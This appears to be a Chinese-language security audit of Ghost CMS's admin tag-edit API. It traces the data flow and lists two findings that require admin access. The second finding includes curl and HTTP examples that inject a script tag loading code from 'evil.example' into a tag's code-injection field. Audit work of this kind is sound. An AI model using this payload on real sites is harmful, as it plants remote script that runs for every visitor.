# 接口审计报告

## 1. 审计入口
- 审计函数：`api.tags.edit`
- 路由/URL：`PUT /ghost/api/admin/tags/:id`
- 文件位置：`ghost/core/core/server/web/api/endpoints/admin/routes.js`
- 认证要求：`mw.authAdminApi`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| Path | `id` | `frame.options.id` | tag id | 是 | 目标标签 ID |
| JSON Body | `tags[0].*` | `frame.data.tags[0]` | tag 对象 | 是 | 名称、slug、visibility、注入字段等 |
| Query | `include` | `frame.options.include` | `count.posts` | 是 | 控制返回 |
| Header | `Authorization` / Cookie | Header | token/session | 是 | 后台认证 |

## 3. 数据流分析

1. 路由在 [ghost/core/core/server/web/api/endpoints/admin/routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):110 注册为 `PUT /ghost/api/admin/tags/:id`。
2. endpoint 位于 [ghost/core/core/server/api/endpoints/tags.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/tags.js):85 的 `edit`：
   - 要求 `id`
   - 调用 `models.Tag.edit(frame.data.tags[0], frame.options)`
   - 若 `model.wasChanged()` 则 `X-Cache-Invalidate: /*`
3. `Tag.onSaving()` 会在编辑时：
   - 若 name 以 `#` 开头则改为 internal
   - 若 slug 变化则重新 `generateSlug()`
4. `formatOnWrite()` 也会处理 `feature_image/og_image/twitter_image/codeinjection_* /canonical_url`。

## 4. 漏洞列表

### 漏洞 1: 标签编辑可修改 slug 与 visibility，影响所有关联文章的分类入口与前台 URL
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  Tag 是共享元数据对象。编辑单个 tag 的 slug、visibility、注入字段会立即影响所有关联文章的标签页入口、主题渲染和站点过滤逻辑。接口还会全站 `cacheInvalidate: /*`，说明影响面是全局的。
- 漏洞触发数据流：
  `PUT /ghost/api/admin/tags/:id`
  -> `api.tags.edit`
  -> `models.Tag.edit`
  -> `Tag.onSaving()/formatOnWrite()`
  -> 所有关联文章共享该标签的新 slug/visibility
- 漏洞触发 URL 参数构造：
```http
PUT /ghost/api/admin/tags/TAG_ID HTTP/1.1
Host: target
Authorization: Ghost ADMIN_TOKEN
Content-Type: application/json

{
  "tags": [
    {
      "id": "TAG_ID",
      "slug": "new-campaign",
      "visibility": "public"
    }
  ]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -i 'https://target/ghost/api/admin/tags/TAG_ID' \
  -X PUT \
  -H 'Authorization: Ghost REDACTED' \
  -H 'Content-Type: application/json' \
  --data '{"tags":[{"id":"TAG_ID","slug":"new-campaign","visibility":"public"}]}'
```
- 影响：
  可批量改变所有关联内容的分类展示与 URL 入口。
- 利用前提：
  需要后台权限。
- 现有防护：
  slug 会自动去重和合法化。

### 漏洞 2: 标签编辑同样可写 `codeinjection_*` 等高风险字段，是共享前端注入面
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  与新增接口相同，编辑接口可以更新 `codeinjection_head`、`codeinjection_foot`、`canonical_url` 等字段。由于标签常被多个文章页、标签归档页复用，恶意修改的影响面可大于单文章。
- 漏洞触发数据流：
  `PUT /ghost/api/admin/tags/:id`
  -> `models.Tag.edit`
  -> `Tag.formatOnWrite()`
  -> 危险字段持久化
- 漏洞触发 URL 参数构造：
```http
PUT /ghost/api/admin/tags/TAG_ID HTTP/1.1
Content-Type: application/json

{
  "tags": [
    {
      "id": "TAG_ID",
      "codeinjection_foot": "<script src='https://evil.example/payload.js'></script>"
    }
  ]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -i 'https://target/ghost/api/admin/tags/TAG_ID' \
  -X PUT \
  -H 'Authorization: Ghost REDACTED' \
  -H 'Content-Type: application/json' \
  --data '{"tags":[{"id":"TAG_ID","codeinjection_foot":"<script src=\"https://evil.example/payload.js\"></script>"}]}'
```
- 影响：
  可形成共享标签页与相关内容页的持久化污染。
- 利用前提：
  需要后台权限。

## 5. 待验证点
- Tag 编辑后是否会同步刷新站点地图、搜索索引等衍生资源。
- integration token 对 tags.edit 的权限边界。
- 输出层是否会在编辑响应中返回危险字段原值。

## 6. 结论
该接口的风险来自“单标签编辑影响多文章”的共享属性。对被控后台而言，它是低噪声的全局内容结构篡改点。
